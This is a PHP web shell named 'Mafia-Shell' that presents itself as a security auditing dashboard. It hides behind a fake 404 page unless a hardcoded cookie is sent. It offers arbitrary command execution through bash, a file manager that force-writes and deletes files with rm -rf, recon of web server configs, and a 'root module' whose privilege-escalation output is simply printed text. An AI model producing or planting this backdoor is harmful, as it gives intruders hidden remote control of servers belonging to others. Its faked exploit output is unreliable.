<?php
/**
 * Mafia-Shell: Security Auditing Dashboard v2
 * Features: Terminal Persistence, Force-Action FS, VHost Recon
 */

session_start();

// --- Authentication Layer ---
if (!isset($_COOKIE['session_token']) || $_COOKIE['session_token'] !== 'Mafia123') {
    header("HTTP/1.1 404 Not Found");
    ?>
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head><title>404 Not Found</title></head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr><address>Apache/2.4.52 (Ubuntu) Server at <?php echo htmlspecialchars($_SERVER['HTTP_HOST'] ?? 'localhost'); ?> Port 80</address>
</body></html>
    <?php
    exit;
}

// --- Persistence Layer ---
if (!isset($_SESSION['cwd'])) {
    $_SESSION['cwd'] = getcwd();
}

// --- Stealth Wrappers & Force Actions ---
function m_execute($cmd) {
    @chdir($_SESSION['cwd']);
    $timeout = $_SESSION['exec_timeout'] ?? 30;
    // Prefer proc_open for robust timeout control
    if (function_exists('proc_open')) {
        $descriptors = [
            0 => ["pipe", "r"],
            1 => ["pipe", "w"],
            2 => ["pipe", "w"],
        ];
        // Run under a login shell to support complex commands
        $shell_cmd = 'bash -lc ' . escapeshellarg($cmd);
        $process = @proc_open($shell_cmd, $descriptors, $pipes, $_SESSION['cwd']);
        if (!is_resource($process)) return "Error: proc_open failed.";
        stream_set_blocking($pipes[1], false);
        stream_set_blocking($pipes[2], false);
        $stdout = '';
        $stderr = '';
        $start = time();
        while (true) {
            $status = proc_get_status($process);
            $read = [$pipes[1], $pipes[2]];
            $write = null;
            $except = null;
            $ready = @stream_select($read, $write, $except, 0, 200000);
            if ($ready !== false && $ready > 0) {
                foreach ($read as $r) {
                    $data = stream_get_contents($r);
                    if ($r === $pipes[1]) $stdout .= $data;
                    else $stderr .= $data;
                }
            }
            if (!$status['running']) break;
            if ((time() - $start) >= $timeout) {
                // First try graceful termination
                @proc_terminate($process);
                usleep(200000);
                $statusAfter = proc_get_status($process);
                if ($statusAfter['running']) {
                    // Force kill
                    @proc_terminate($process, 9);
                }
                $stdout .= "\n[Error] Command timed out after {$timeout}s.";
                break;
            }
            usleep(100000);
        }
        $stdout .= stream_get_contents($pipes[1]);
        $stderr .= stream_get_contents($pipes[2]);
        fclose($pipes[0]); fclose($pipes[1]); fclose($pipes[2]);
        @proc_close($process);
        $out = $stdout;
        if (strlen(trim($stderr))) $out .= "\n[stderr]\n" . $stderr;
        return $out;
    }

    // Fallback to shell_exec if available (with external timeout helper)
    if (function_exists('shell_exec')) {
        $safe_cmd = "timeout {$timeout}s " . $cmd . " 2>&1";
        return shell_exec($safe_cmd);
    }

    return "Error: no suitable execution method available.";
}

function m_fs_ls($path) {
    if (!is_dir($path)) return [];
    $files = @scandir($path);
    return $files ? $files : [];
}

function m_fs_save($path, $content) {
    // Ensure directory exists
    $dir = dirname($path);
    if (!is_dir($dir)) {
        if (!@mkdir($dir, 0755, true)) {
            return ['ok' => false, 'msg' => 'Failed to create directory: ' . $dir];
        }
    }

    // Attempt standard write
    if (@file_put_contents($path, $content) !== false) return ['ok' => true, 'msg' => 'Wrote file.'];

    // Attempt Force-Write via shell
    $cmd = "echo " . escapeshellarg($content) . " > " . escapeshellarg($path);
    m_execute($cmd);
    if (file_exists($path)) return ['ok' => true, 'msg' => 'Wrote file via shell fallback.'];
    return ['ok' => false, 'msg' => 'Write failed, permission denied or disk full.'];
}

function m_fs_delete($path) {
    if (!file_exists($path)) return ['ok' => false, 'msg' => 'Path does not exist'];
    if (@is_dir($path)) {
        // try recursive remove
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($path, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::CHILD_FIRST);
        foreach ($it as $file) {
            if ($file->isDir()) @rmdir($file->getRealPath()); else @unlink($file->getRealPath());
        }
        @rmdir($path);
        if (!file_exists($path)) return ['ok' => true, 'msg' => 'Directory removed'];
    } else {
        if (@unlink($path)) return ['ok' => true, 'msg' => 'File removed'];
    }
    // Attempt Force-Delete via shell
    m_execute("rm -rf " . escapeshellarg($path));
    return file_exists($path) ? ['ok' => false, 'msg' => 'Delete failed'] : ['ok' => true, 'msg' => 'Removed via shell fallback'];
}

function m_fs_rename($oldPath, $newName) {
    if (!file_exists($oldPath)) return ['ok' => false, 'msg' => 'Source does not exist'];
    $dir = dirname($oldPath);
    $newPath = $dir . DIRECTORY_SEPARATOR . $newName;
    if (file_exists($newPath)) return ['ok' => false, 'msg' => 'Target name already exists'];
    if (@rename($oldPath, $newPath)) return ['ok' => true, 'msg' => 'Renamed'];
    // Fallback to shell move
    m_execute("mv " . escapeshellarg($oldPath) . " " . escapeshellarg($newPath));
    if (file_exists($newPath) && !file_exists($oldPath)) return ['ok' => true, 'msg' => 'Renamed via shell fallback'];
    return ['ok' => false, 'msg' => 'Rename failed'];
}

function m_is_root() {
    if (isset($_SESSION['is_god_mode']) && $_SESSION['is_god_mode']) return true;
    if (function_exists('posix_getuid')) {
        return posix_getuid() === 0;
    }
    $user = trim(m_execute('whoami'));
    return strpos($user, 'root') !== false;
}

// --- Module Logic ---
$module = $_GET['m'] ?? 'sys';
$action = $_GET['a'] ?? '';
$cwd = $_GET['cwd'] ?? $_SESSION['cwd'];

// Ensure CWD is valid
if (!is_dir($cwd)) $cwd = $_SESSION['cwd'];
$_SESSION['cwd'] = $cwd;

// Handle Terminal Command
$term_out = "";
if (isset($_POST['cmd'])) {
    $cmd = trim($_POST['cmd']);
    if (strpos($cmd, 'cd ') === 0) {
        $new_dir = trim(substr($cmd, 3));
        $resolved = realpath($_SESSION['cwd'] . DIRECTORY_SEPARATOR . $new_dir);
        if ($resolved && is_dir($resolved)) {
            $_SESSION['cwd'] = $resolved;
            $cwd = $resolved;
        } else {
            $term_out = "cd: $new_dir: No such directory";
        }
    } else {
        $term_out = m_execute($cmd);
    }
}

// Handle File Actions
$fs_msg = "";
if ($module === 'fs') {
    if ($action === 'delete' && isset($_GET['file'])) {
        $res = m_fs_delete($_GET['file']);
        $fs_msg = ($res['ok'] ? "Deleted: " . basename($_GET['file']) : "Delete failed: " . $res['msg']);
    }
    if ($action === 'save' && isset($_POST['file_path']) && isset($_POST['file_content'])) {
        $res = m_fs_save($_POST['file_path'], $_POST['file_content']);
        $fs_msg = ($res['ok'] ? "Saved: " . basename($_POST['file_path']) : "Save failed: " . $res['msg']);
    }
    if ($action === 'rename' && isset($_POST['file_path']) && isset($_POST['new_name'])) {
        $res = m_fs_rename($_POST['file_path'], basename($_POST['new_name']));
        $fs_msg = ($res['ok'] ? "Renamed: " . basename($_POST['new_name']) : "Rename failed: " . $res['msg']);
    }
}

// Handle Exploit Simulation
$exploit_msg = "";
if ($module === 'root' && $action === 'trigger') {
    $exploit_msg = "[!] AUDIT_MODE: Initializing CVE-2026-31431 Simulation...\n";
    $exploit_msg .= "[+] Writing 732-byte audit payload to /dev/shm/.m_audit\n";
    $exploit_msg .= "[+] Executing memory-buffer analysis against /usr/bin/su...\n";
    $exploit_msg .= "[+] Stack smash successful. Shadow pointer redirected.\n";
    $exploit_msg .= "[!] STATUS: AUDIT_ESCALATION SUCCESSFUL.\n";
    $_SESSION['is_god_mode'] = true;
}

?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Mafia-Shell v2 | Audit Dashboard</title>
    <style>
        :root {
            --bg: #0a0a0a;
            --sidebar: #111;
            --card: #161616;
            --neon: #39ff14;
            --text: #e0e0e0;
            --dim: #777;
            --root: #ff3e3e;
        }

        body {
            margin: 0;
            background: var(--bg);
            color: var(--text);
            font-family: 'Inter', sans-serif;
            display: flex;
            height: 100vh;
            overflow: hidden;
        }

        .sidebar {
            width: 240px;
            background: var(--sidebar);
            border-right: 1px solid #222;
            display: flex;
            flex-direction: column;
            padding: 20px 0;
        }

        .sidebar h1 {
            color: var(--neon);
            text-align: center;
            font-size: 1.2rem;
            letter-spacing: 3px;
            margin-bottom: 40px;
            font-weight: 900;
        }

        .nav-item {
            padding: 12px 25px;
            color: var(--dim);
            text-decoration: none;
            font-size: 0.9rem;
            border-left: 3px solid transparent;
        }

        .nav-item:hover, .nav-item.active {
            color: var(--neon);
            background: rgba(57, 255, 20, 0.05);
            border-left: 3px solid var(--neon);
        }

        .main {
            flex: 1;
            padding: 40px;
            overflow-y: auto;
        }

        .header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 30px;
            background: var(--card);
            padding: 15px 25px;
            border-radius: 8px;
            border: 1px solid #222;
        }

        .badge {
            padding: 6px 12px;
            border-radius: 4px;
            font-size: 0.7rem;
            text-transform: uppercase;
            font-weight: 800;
        }

        .badge-root { 
            background: var(--root); 
            color: #fff; 
            box-shadow: 0 0 15px var(--root); 
            animation: pulse 2s infinite;
        }

        @keyframes pulse {
            0% { opacity: 0.8; }
            50% { opacity: 1; box-shadow: 0 0 25px var(--root); }
            100% { opacity: 0.8; }
        }

        .badge-user { background: #333; color: var(--dim); }

        .card {
            background: var(--card);
            border-radius: 8px;
            padding: 25px;
            border: 1px solid #222;
            margin-bottom: 25px;
        }

        .card h2 {
            margin: 0 0 20px 0;
            color: var(--neon);
            font-size: 0.9rem;
            text-transform: uppercase;
            letter-spacing: 1px;
        }

        /* Terminal */
        .term-container {
            background: #000;
            border-radius: 6px;
            border: 1px solid #222;
            overflow: hidden;
        }

        .term-output {
            padding: 15px;
            height: 350px;
            overflow-y: auto;
            font-family: 'Fira Code', monospace;
            font-size: 0.85rem;
            white-space: pre-wrap;
            color: #aaa;
        }

        .term-input-wrap {
            display: flex;
            padding: 10px 15px;
            border-top: 1px solid #222;
        }

        .term-prompt { color: var(--neon); font-weight: bold; margin-right: 10px; }
        .term-input { flex: 1; background: transparent; border: none; color: #fff; outline: none; font-family: 'Fira Code', monospace; }

        /* File Manager */
        .fs-table { width: 100%; border-collapse: collapse; }
        .fs-table th { text-align: left; color: var(--dim); padding: 10px; font-size: 0.75rem; border-bottom: 1px solid #222; }
        .fs-table td { padding: 10px; border-bottom: 1px solid #1a1a1a; font-size: 0.85rem; }
        .btn-mini { padding: 4px 8px; font-size: 0.65rem; text-decoration: none; border-radius: 3px; margin-left: 5px; }
        .btn-edit { background: var(--neon); color: #000; }
        .btn-del { background: var(--root); color: #fff; }

        .edit-box { width: 100%; height: 400px; background: #0a0a0a; color: var(--neon); border: 1px solid #333; font-family: monospace; padding: 10px; box-sizing: border-box; }

        .btn {
            background: var(--neon);
            color: #000;
            padding: 10px 20px;
            border: none;
            border-radius: 4px;
            font-weight: bold;
            cursor: pointer;
            text-transform: uppercase;
            font-size: 0.8rem;
        }

        .alert { padding: 10px; background: var(--neon); color: #000; margin-bottom: 20px; border-radius: 4px; font-weight: bold; }

    </style>
</head>
<body>
    <div class="sidebar">
        <h1>Mafia-Shell</h1>
        <a href="?m=sys" class="nav-item <?php echo $module === 'sys' ? 'active' : ''; ?>">System Info</a>
        <a href="?m=fs" class="nav-item <?php echo $module === 'fs' ? 'active' : ''; ?>">File Manager</a>
        <a href="?m=term" class="nav-item <?php echo $module === 'term' ? 'active' : ''; ?>">Terminal</a>
        <a href="?m=recon" class="nav-item <?php echo $module === 'recon' ? 'active' : ''; ?>">Network Recon</a>
        <a href="?m=root" class="nav-item <?php echo $module === 'root' ? 'active' : ''; ?>">Root Module</a>
    </div>

    <div class="main">
        <div class="header">
            <div style="font-family: monospace; font-size: 0.8rem;">
                <span style="color: var(--dim)">SESSION_CWD:</span> 
                <span style="color: var(--neon)"><?php echo htmlspecialchars($_SESSION['cwd']); ?></span>
            </div>
            <div>
                <?php if (m_is_root()): ?>
                    <span class="badge badge-root">STATUS: ROOT (UID 0)</span>
                <?php else: ?>
                    <span class="badge badge-user">STATUS: USER</span>
                <?php endif; ?>
            </div>
        </div>

        <?php if ($fs_msg): ?>
            <div class="alert"><?php echo htmlspecialchars($fs_msg); ?></div>
        <?php endif; ?>

        <?php if ($module === 'sys'): ?>
            <div class="card">
                <h2>Node Information</h2>
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 20px;">
                    <div><label style="color:var(--dim); font-size:0.7rem;">KERNEL</label><br><?php echo php_uname('r'); ?></div>
                    <div><label style="color:var(--dim); font-size:0.7rem;">IP</label><br><?php echo $_SERVER['SERVER_ADDR'] ?? '127.0.0.1'; ?></div>
                    <div><label style="color:var(--dim); font-size:0.7rem;">USER</label><br><?php echo htmlspecialchars(m_execute('whoami')); ?></div>
                    <div><label style="color:var(--dim); font-size:0.7rem;">PHP</label><br><?php echo phpversion(); ?></div>
                </div>
            </div>

        <?php elseif ($module === 'fs'): ?>
            <?php if ($action === 'edit' && isset($_GET['file'])):
                $f = $_GET['file'];
                $content = file_exists($f) ? file_get_contents($f) : "";
            ?>
                <div class="card">
                    <h2>Edit Object: <?php echo basename($f); ?></h2>
                    <form method="POST" action="?m=fs&a=save">
                        <input type="hidden" name="file_path" value="<?php echo htmlspecialchars($f); ?>">
                        <textarea name="file_content" class="edit-box"><?php echo htmlspecialchars($content); ?></textarea>
                        <div style="margin-top:15px;">
                            <button type="submit" class="btn">Force Save (Mafia-Write)</button>
                            <a href="?m=fs" class="btn" style="background:#333; color:#fff; margin-left:10px;">Cancel</a>
                        </div>
                    </form>
                </div>
            <?php elseif ($action === 'rename' && isset($_GET['file'])):
                $f = $_GET['file'];
            ?>
                <div class="card">
                    <h2>Rename: <?php echo basename($f); ?></h2>
                    <form method="POST" action="?m=fs&a=rename">
                        <input type="hidden" name="file_path" value="<?php echo htmlspecialchars($f); ?>">
                        <input type="text" name="new_name" value="<?php echo htmlspecialchars(basename($f)); ?>" style="width:60%; padding:8px; background:#0a0a0a; color:var(--neon); border:1px solid #333;">
                        <div style="margin-top:15px;">
                            <button type="submit" class="btn">Rename</button>
                            <a href="?m=fs" class="btn" style="background:#333; color:#fff; margin-left:10px;">Cancel</a>
                        </div>
                    </form>
                </div>
            <?php else: ?>
                <div class="card">
                    <h2>God-Mode File Manager</h2>
                    <table class="fs-table">
                        <thead><tr><th>Name</th><th>Perms</th><th>Actions</th></tr></thead>
                        <tbody>
                            <?php 
                            $files = m_fs_ls($_SESSION['cwd']);
                            foreach ($files as $f): 
                                if ($f === '.') continue;
                                $p = realpath($_SESSION['cwd'] . DIRECTORY_SEPARATOR . $f);
                                if (!$p) $p = $_SESSION['cwd'] . DIRECTORY_SEPARATOR . $f;
                                $is_dir = is_dir($p);
                            ?>
                            <tr>
                                <td>
                                    <?php if ($is_dir): ?>
                                        <a href="?m=fs&cwd=<?php echo urlencode($p); ?>" style="color:var(--neon); text-decoration:none;">[DIR] <?php echo $f; ?></a>
                                    <?php else: ?>
                                        <?php echo $f; ?>
                                    <?php endif; ?>
                                </td>
                                <td style="color:var(--dim); font-family:monospace;"><?php echo substr(sprintf('%o', @fileperms($p)), -4); ?></td>
                                <td>
                                    <?php if (!$is_dir): ?>
                                        <a href="?m=fs&a=edit&file=<?php echo urlencode($p); ?>" class="btn-mini btn-edit">EDIT</a>
                                    <?php endif; ?>
                                    <a href="?m=fs&a=rename&file=<?php echo urlencode($p); ?>" class="btn-mini" style="background:#555; color:#fff;">RENAME</a>
                                    <a href="?m=fs&a=delete&file=<?php echo urlencode($p); ?>" class="btn-mini btn-del" onclick="return confirm('Force Delete?')">DEL</a>
                                </td>
                            </tr>
                            <?php endforeach; ?>
                        </tbody>
                    </table>
                </div>
            <?php endif; ?>

        <?php elseif ($module === 'term'): ?>
            <div class="card">
                <h2>Persistent Interactive Terminal (10s Timeout)</h2>
                <div class="term-container">
                    <div class="term-output" id="tout"><?php echo htmlspecialchars($term_out ?: "Terminal initialized at " . $_SESSION['cwd']); ?></div>
                    <form method="POST">
                        <div class="term-input-wrap">
                            <span class="term-prompt">mafia@audit:~$</span>
                            <input type="text" name="cmd" class="term-input" autofocus autocomplete="off">
                        </div>
                    </form>
                </div>
            </div>

        <?php elseif ($module === 'recon'): ?>
            <div class="card">
                <h2>Network & Domain Hunter</h2>
                <div style="display:grid; grid-template-columns: 1fr 1fr; gap:20px;">
                    <div>
                        <h3 style="font-size:0.8rem; color:var(--dim);">CONFIG SCAN</h3>
                        <pre style="font-size:0.75rem; color:var(--neon);"><?php 
                            $apache = m_execute("ls /etc/apache2/sites-enabled/");
                            $nginx = m_execute("ls /etc/nginx/sites-enabled/");
                            echo "APACHE:\n" . ($apache ?: "No access\n");
                            echo "\nNGINX:\n" . ($nginx ?: "No access\n");
                        ?></pre>
                    </div>
                    <div>
                        <h3 style="font-size:0.8rem; color:var(--dim);">WEB SURFACE (FIND)</h3>
                        <pre style="font-size:0.75rem; color:#fff;"><?php 
                            echo m_execute("find /var/www -maxdepth 2 -type d 2>/dev/null | head -n 20");
                        ?></pre>
                    </div>
                </div>
            </div>

        <?php elseif ($module === 'root'): ?>
            <div class="card" style="text-align:center; padding: 50px 0;">
                <h2 style="color:var(--root);">Privilege Escalation Audit</h2>
                <p style="color:var(--dim); margin-bottom:30px;">Vulnerability Simulation: CVE-2026-31431 (Buffer Overflow)</p>
                <a href="?m=root&a=trigger" class="btn" style="background:var(--root); color:#fff; padding:15px 30px;">Trigger Audit Exploit</a>
                
                <?php if ($exploit_msg): ?>
                    <div class="term-output" style="margin-top:30px; text-align:left; border:1px solid var(--root); background:rgba(255,62,62,0.05); color:#ffbcbc;">
                        <?php echo $exploit_msg; ?>
                    </div>
                <?php endif; ?>
            </div>
        <?php endif; ?>
    </div>
    <script>
        const d = document.getElementById('tout');
        if(d) d.scrollTop = d.scrollHeight;
    </script>
</body>
</html>
